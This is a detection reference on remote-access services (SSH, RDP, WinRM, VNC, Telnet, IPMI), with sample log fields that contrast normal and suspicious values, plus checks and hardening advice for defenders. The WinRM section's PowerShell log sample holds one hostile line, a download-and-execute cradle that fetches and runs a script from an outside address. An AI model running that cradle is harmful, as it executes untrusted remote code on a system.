# Remote access

reviewed: 2026-12-23

## ssh
ports: 22
also: Secure Shell, OpenSSH, sshd, SFTP, SCP
attack: T1021.004, T1110, T1572
events: ref-linux-journalctl-and-linux-logging, ref-network-telemetry-zeek
links: attack-ssh-abuse, attack-brute-force-and-password-guessing, attack-ssh-authorized-keys-persistence, artefact-ssh-private-keys, artefact-ssh-agent-sockets-and-forwarded-identities
source: RFC 4251, how SSH is built | https://www.rfc-editor.org/rfc/rfc4251
source: OpenBSD manual, sshd | https://man.openbsd.org/sshd
source: OpenBSD manual, sshd_config | https://man.openbsd.org/sshd_config
source: OpenSSH, the lines it logs | https://github.com/openssh/openssh-portable/blob/master/auth.c
source: OpenSSH 9.8, what changed | https://www.openssh.com/txt/release-9.8
source: Go's SSH library, the name it gives | https://github.com/golang/crypto/blob/master/ssh/transport.go
source: Zeek, the SSH log | https://docs.zeek.org/en/master/scripts/base/protocols/ssh/main.zeek.html

SSH lets you work on another computer from your own keyboard. Everything between the two is encrypted, and each side proves who it is before the work begins.

Linux servers, routers and firewalls are looked after this way. Whoever can sign in can usually change the whole machine, and a copied key goes on working until somebody removes it.

### Steps
who: you = Your computer | runs ssh | laptop
who: srv = Server | runs sshd | server

you > srv: "Hello, which version are you?"
Both sides give the name of their software, in the clear. Then they agree on a secret, and the encryption starts.
log: srv | Zeek ssh.log | on your network
id.orig_h = 10.0.4.12 ~ 198.51.100.21 ! An address on the internet. Can people reach this server from there?
id.resp_p = 22
client = SSH-2.0-OpenSSH_9.6 ~ SSH-2.0-Go ! Not the program a person types in. This is what a tool written in Go says.

srv > you: "Here is my key"
Your computer compares it with the one it saw last time, to be sure that this is the same server.
quiet: The server's key is kept in ~/.ssh/known_hosts, but no log is written. ~ You see a loud warning that the key has changed. Either the server was rebuilt, or somebody is standing in between. Only the person at the keyboard knows, so ask them.

you > srv: "I am j.smith, and here is my proof"
A key is the best proof. It signs a message, and never leaves your computer. A password is sent to the server, so it can be guessed.
log: srv | systemd journal | on the server
SYSLOG_IDENTIFIER = sshd-session
MESSAGE = Accepted publickey for j.smith from 10.0.4.12 port 51514 ssh2: ED25519 SHA256:k2Xw...9Fa ~ Accepted password for admin from 198.51.100.21 port 40122 ssh2 ! It worked with a password. Read the lines above it: a long run of "Failed password" means that it was guessed.
then: Before OpenSSH 9.8, the name in the first line is "sshd". Search for both, or you will miss some of your servers.

you > srv: Do the work, and leave
The network cannot see what was typed. It can see how long it took, and how much came back.
log: srv | Zeek conn.log | on your network
service = ssh
duration = 1264.2 ~ 31840.5 ! Nearly nine hours, in seconds. People take breaks. Tunnels do not.
resp_bytes = 48213 ~ 9126805504 ! Nine gigabytes came out of the server. Typing makes kilobytes.

### Check
- List a week of "Accepted" lines, and put a person or a tool beside each name, address and key.
- Print the fingerprint of every key that is allowed in, using ssh-keygen -lf on each authorized_keys file. Remove any that nobody claims.
- Ask why a server is making SSH connections of its own. That is how an intruder moves on to the next one.

### Normal
People sign in during the day, from the office or the VPN. Backups and setup tools do so around the clock, always with the same key and from the same place. A server that faces the internet also sees a steady stream of failed guesses.

### Stop
- Allow keys only: set PasswordAuthentication to no, as OpenSSH allows passwords unless told otherwise.
- Let the VPN or one guarded server reach it, and nothing else.
- Set AllowTcpForwarding to no wherever nobody needs a tunnel.

### Find
Its settings | /etc/ssh/sshd_config | Linux | path | Other files can be pulled in from here, so also run the next line.
What is really in force | sudo sshd -T | Linux | command | Prints every setting in use, after all of the files have been read.
Who may sign in with a key | ~/.ssh/authorized_keys | Linux | path | One for each account. Do not forget root's.
Sign-ins | journalctl SYSLOG_IDENTIFIER=sshd-session SYSLOG_IDENTIFIER=sshd | Linux | command | Finds both names. Older systems also write to /var/log/auth.log or /var/log/secure.

## rdp
ports: 3389
also: Remote Desktop, mstsc, Terminal Services, NLA, RDS
attack: T1021.001, T1110, T1563.002, T1133
events: evt-4624, evt-4625, rdp-1149, rdp-4778
links: attack-rdp-abuse-and-session-hijacking, attack-brute-force-and-password-guessing, attack-ransomware, artefact-saved-rdp-credentials
source: Microsoft, Remote Desktop Services | https://learn.microsoft.com/en-us/windows-server/remote/remote-desktop-services/welcome-to-rds
source: Microsoft, who may connect | https://learn.microsoft.com/en-us/windows-server/remote/remote-desktop-services/clients/remote-desktop-allow-access
source: Microsoft, event 4624 | https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4624
source: Zeek, the RDP log | https://docs.zeek.org/en/master/scripts/base/protocols/rdp/main.zeek.html
source: CISA, StopRansomware guide | https://www.cisa.gov/stopransomware/ransomware-guide

Remote Desktop shows you another Windows computer's screen, and sends it your mouse and keyboard. To that computer, you are sitting in front of it.

Ransomware gangs like it because a guessed or bought password gives them a full desktop. One server left open to the internet is enough.

### Steps
who: you = Your computer | runs mstsc | laptop
who: srv = Remote computer | shares its desktop | server

you > srv: "I would like a desktop"
Before anything is shown, the two agree on how to protect the connection.
log: srv | Zeek rdp.log | on your network
id.orig_h = 10.0.9.5 ~ 198.51.100.34 ! An address on the internet. This server should not be reachable from there.
security_protocol = HYBRID ~ RDP ! The old way, with no check of who you are before the desktop starts.
client_name = LAPTOP-07

you > srv: "I am j.smith"
With Network Level Authentication you prove it first, and get a desktop afterwards.
log: srv | Security log, event 4624 | on the remote computer
Logon Type = 10
Account Name = j.smith ~ administrator ! Look just before this for a run of event 4625, which means that it was guessed.
Source Network Address = 10.0.9.5 ~ 198.51.100.34

srv > you: The screen, many times a second
Files and the clipboard can travel along with it.
log: srv | Zeek conn.log | on your network
duration = 2710.4
orig_bytes = 912004 ~ 734003200 ! Seven hundred megabytes went in. Nobody types that much, so tools were copied over.
resp_bytes = 48211930

you > srv: Close the window
Closing the window leaves your session running. Signing out ends it.
log: srv | Security log, event 4779 | on the remote computer
Account Name = j.smith
Client Name = LAPTOP-07 ~ DESKTOP-7QK2 ! Not one of your computer names. Client names give away the attacker's own machine.

### Check
- Search the internet's view of your own addresses for port 3389, and close whatever you find.
- List logon type 10 for a month, by person and by where they came from.
- Look for sessions that were left open for days. Anybody who becomes administrator can step into one.

### Normal
Administrators to servers in working hours, and people working from home through the VPN. Client names follow your own naming pattern.

### Stop
- Put it behind a VPN or an RD Gateway that asks for a second factor.
- Keep Network Level Authentication on.
- Sign out sessions that have been idle for an hour or two.

### Find
Is it on? | HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server | Windows | registry | fDenyTSConnections is 0 when people may connect.
Who is on now | qwinsta | Windows | command | Shows sessions that were left behind too.
Connections in | Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational | Windows | log | Event 1149. Despite its wording, it does not prove that a sign-in worked.
Connections out | HKCU\Software\Microsoft\Terminal Server Client\Servers | Windows | registry | On the computer they came from: every server that person has used.

## winrm-wsman
ports: 5985, 5986
also: Windows Remote Management, PowerShell Remoting, Enter-PSSession, Invoke-Command, Evil-WinRM, WS-Management
attack: T1021.006, T1059.001
events: evt-4624, evt-ps-4104, sysmon-1, ref-windows-powershell-for-defenders, evt-winrm-91
links: attack-powershell-abuse, attack-pass-the-hash, service-rdp
source: Microsoft, setting up WinRM | https://learn.microsoft.com/en-us/windows/win32/winrm/installation-and-configuration-for-windows-remote-management
source: Microsoft, how it is protected | https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/winrm-security
source: Sigma, a remote PowerShell session | https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_winrm_remote_powershell_session_process.yml
source: JPCERT, what WinRM leaves behind | https://jpcertcc.github.io/ToolAnalysisResultSheet/details/WinRM.htm

WinRM lets an administrator run PowerShell on another Windows computer, or on hundreds at once.

It is a safe way to manage servers when it is locked down. In the wrong hands it is a quiet one: no window opens, no file has to be copied, and it looks like ordinary admin work.

### Steps
who: you = Administrator | types the command | laptop
who: srv = Server | runs it | server

you > srv: "I am adm.wong, open a session"
It travels as a web request on a port of its own. The contents are encrypted, even on the HTTP port.
log: srv | Security log, event 4624 | on the server
Logon Type = 3
Account Name = adm.wong
Source Network Address = 10.0.9.5 ~ 10.0.4.12 ! A desk computer in the sales team. Administrators do not work from there.
Authentication Package = Kerberos ~ NTLM ! Tools that have only a password hash must use this.

you > srv: "Run this for me"
A program called wsmprovhost.exe does the work, and everything that you start hangs below it.
log: srv | Sysmon log, event 1 | on the server
ParentImage = C:\Windows\System32\wsmprovhost.exe
Image = C:\Windows\System32\ipconfig.exe ~ C:\Windows\System32\whoami.exe ! The first thing that a stranger asks. Administrators know who they are.
User = CORP\adm.wong

srv > you: "This is what it printed"
PowerShell on the server can keep a copy of the command itself.
log: srv | PowerShell log, event 4104 | on the server
ScriptBlockText = Get-Service Spooler ~ IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.80/a.ps1') ! Fetches a script from the internet and runs it at once, without saving it.

### Check
- List every program that wsmprovhost.exe has started in the last month.
- Match the addresses with your administrators' own computers.
- See whether 5985 is open on desk computers. They seldom need it.

### Normal
Management servers run the same checks on every machine, on the hour. A few people open sessions by hand to a few servers.

### Stop
- Let only management computers reach 5985 and 5986.
- Use "Just Enough Administration", so that a helper gets five commands and not all of them.
- Turn on script block logging everywhere, as it is the only record of what was typed.

### Find
Is it listening? | winrm enumerate winrm/config/listener | Windows | command | Servers have it on by default. Desk computers do not.
Who may use it | Get-PSSessionConfiguration | Windows | command | Look at the Permission line.
Its own log | Microsoft-Windows-WinRM/Operational | Windows | log | On both ends, so also useful for finding where somebody went next.

## vnc
ports: 5900
also: RFB, TightVNC, RealVNC, UltraVNC, TigerVNC, screen sharing
attack: T1021.005, T1110, T1133
events: ref-network-telemetry-zeek
links: service-rdp, attack-brute-force-and-password-guessing
source: RFC 6143, how VNC talks | https://www.rfc-editor.org/rfc/rfc6143
source: Zeek, the VNC log | https://docs.zeek.org/en/master/scripts/base/protocols/rfb/main.zeek.html
source: Shadowserver, VNC on the open internet | https://www.shadowserver.org/what-we-do/network-reporting/accessible-vnc-report/
source: MITRE ATT&CK, VNC | https://attack.mitre.org/techniques/T1021/005/

VNC shares a screen, a mouse and a keyboard between any two kinds of computer. It is common on factory panels, kiosks and small Linux machines.

The basic version checks one short password, with no user name, and then sends the screen without encryption. Some panels ask for no password at all, and people find them on the internet every day.

### Steps
who: you = Your computer | wants to see the screen | laptop
who: srv = Control panel | shares its screen | app

srv > you: "I speak version 3.8"
The server talks first, so a scanner knows what it has found straight away.
log: srv | Zeek rfb.log | on your network
id.resp_p = 5900
id.orig_h = 10.0.6.4 ~ 203.0.113.190 ! Somebody on the internet is looking at your panel.

you > srv: "Here is the password"
The server sends a riddle, and the password is used to answer it. Only its first eight letters count.
log: srv | Zeek rfb.log | on your network
authentication_method = VNC ~ None ! No password was asked for.
auth = T

srv > you: The screen
From here on you see and touch what the operator does.
log: srv | Zeek rfb.log | on your network
desktop_name = LINE2-PANEL
share_flag = T
width = 1280

### Check
- Find every VNC server on your network, and ask each owner what it is for.
- Try each one without a password. Do the same from outside.
- Look for VNC on servers where nobody installed it, as intruders bring their own copy.

### Normal
A few engineers and one or two support firms, to the same few machines. Sessions last minutes, not days.

### Stop
- Never let it be reached from the internet. Go through a VPN.
- Pick a version that encrypts the connection, and that asks for a name as well as a password.
- Where people only need to look, turn on view-only.

### Find
Who listens here | ss -tlnp 'sport >= :5900 and sport <= :5910' | Linux | command | The second screen uses 5901, and so on.
On Windows | Get-NetTCPConnection -LocalPort 5900 -State Listen | Windows | command | Then look up OwningProcess.
A saved password | ~/.vnc/passwd | Linux | path | Scrambled with a key that everybody knows, so treat it as plain text.

## telnet
ports: 23
also: in.telnetd, Mirai
attack: T1021, T1040, T1110.001, T1078.001
events: ref-network-telemetry-zeek
links: service-ssh, attack-snmp-abuse, attack-brute-force-and-password-guessing
source: RFC 854, Telnet | https://www.rfc-editor.org/rfc/rfc854
source: CISA, the Mirai botnet | https://www.cisa.gov/news-events/alerts/2016/10/14/heightened-ddos-threat-posed-mirai-and-other-botnets
source: Shadowserver, Telnet on the open internet | https://www.shadowserver.org/what-we-do/network-reporting/accessible-telnet-report/
source: Zeek, the connection log | https://docs.zeek.org/en/master/scripts/base/protocols/conn/main.zeek.html

Telnet gives you a command line on another machine, and is older than the web. SSH replaced it for good reason: Telnet encrypts nothing.

Your name, your password and every key you press can be read by anybody on the way. It lives on in old switches, cameras and factory machines, and botnets such as Mirai got in by trying the passwords they were sold with.

### Steps
who: you = Your computer | runs telnet | laptop
who: srv = Old switch | asks for a password | switch

you > srv: Connect
There is no greeting that proves who the other side is.
log: srv | Zeek conn.log | on your network
id.orig_h = 10.0.9.5 ~ 203.0.113.44 ! From the internet. Robots try this port all day, everywhere.
id.resp_p = 23
conn_state = SF

you > srv: "admin", then the password
Each letter is sent on its own, in the clear.
quiet: Most devices keep only a short line in their own log, if anything. ~ There may be no record at all. To see what was typed, you would need a copy of the traffic, and so would a thief.

srv > you: Its command line
Now you can do whatever that account may do.
log: srv | Zeek conn.log | on your network
duration = 95.2
orig_bytes = 402 ~ 61 ! Too short for a person. A script signed in, ran one line and left.
resp_bytes = 20418

### Check
- Scan your own network for port 23, and give every find an owner and an end date.
- Look at what the device did next. A camera that starts connecting to other people's port 23 has joined a botnet.
- Try the password it was sold with, before somebody else does.

### Normal
On most networks, none. Where old equipment remains, one or two engineers use it from a management network.

### Stop
- Turn it off and use SSH.
- Where a machine knows nothing else, put it behind a gateway that you reach with SSH.
- Change the password it came with on the day it is installed.

### Find
On a Cisco device | show running-config, then find "transport input" | Network | command | "transport input ssh" means that Telnet is off.
On Linux | ss -tlnp 'sport = :23' | Linux | command | Nothing should be listening.
On Windows | Get-WindowsOptionalFeature -Online -FeatureName TelnetClient | Windows | command | Only the client is left. Windows no longer has a Telnet server.

## ipmi-rmcp
ports: 623
also: BMC, iLO, iDRAC, baseboard management controller, Redfish, ipmitool
attack: T1078.001, T1110.002, T1542
events: ref-network-telemetry-zeek
links: attack-ipmi-and-bmc-abuse, attack-bootkit
source: CISA, risks of IPMI | https://www.cisa.gov/news-events/alerts/2013/07/26/risks-using-intelligent-platform-management-interface-ipmi
source: NVD, the password hash that anybody can ask for | https://nvd.nist.gov/vuln/detail/CVE-2013-4786
source: Rapid7, testing IPMI | https://www.rapid7.com/blog/post/2013/07/02/a-penetration-testers-guide-to-ipmi/
source: ipmitool, its manual | https://github.com/ipmitool/ipmitool/blob/master/doc/ipmitool.1.in

Most servers have a second, tiny computer inside, which works even when the server is switched off. IPMI is how you talk to it, to turn the power on, watch the screen or install a system.

Whoever controls it controls the server, below Windows or Linux and out of sight of everything that runs on them. Reinstalling the server does not remove them.

### Steps
who: you = Administrator | runs ipmitool | laptop
who: bmc = Management chip | inside the server | gear
who: srv = The server | may be switched off | server

you > bmc: "I am admin"
The rules of IPMI 2.0 make the chip send back a hash of that account's password, before you have proved anything.
log: bmc | Zeek conn.log | on your network
proto = udp
id.orig_h = 10.0.9.5 ~ 10.0.4.12 ! Not an administrator's computer. It now has a hash, and can guess the password in its own time.
id.resp_p = 623

you > bmc: "Show me the screen"
You see what a monitor plugged into the server would show, even while it starts.
log: bmc | The chip's own event log | on the management page
event = Administrator signed in from 10.0.9.5 ~ User "support2" added ! A new account. Nobody inside the server's own system can see it.
then: The wording differs from maker to maker. Send these events to your log server, as the chip keeps only a few.

bmc > srv: "Restart from this disk image"
The chip can plug in a virtual disk and press the power button.
quiet: The server sees an ordinary restart. ~ The server sees a restart that nobody planned, and may start from a disk that nobody plugged in.

### Check
- Find every one of these chips. They often have an address that nobody wrote down.
- List the accounts on each, and compare them between servers of the same kind.
- Explain any restart that has no ticket.

### Normal
A monitoring system reads temperatures and fans every few minutes. People sign in only when something has broken.

### Stop
- Put them on a network of their own, which only administrators can reach.
- Use a long, different password on each. The hash can always be asked for, so length is all that protects it.
- Turn off IPMI over the network if you only use the web page, and install the maker's updates.

### Find
Its accounts | ipmitool user list 1 | Linux | command | Run it on the server itself, as root.
Its address | ipmitool lan print 1 | Linux | command | Look for one that you did not expect.
Its history | ipmitool sel list | Linux | command | Fans, power and, on some makes, sign-ins.
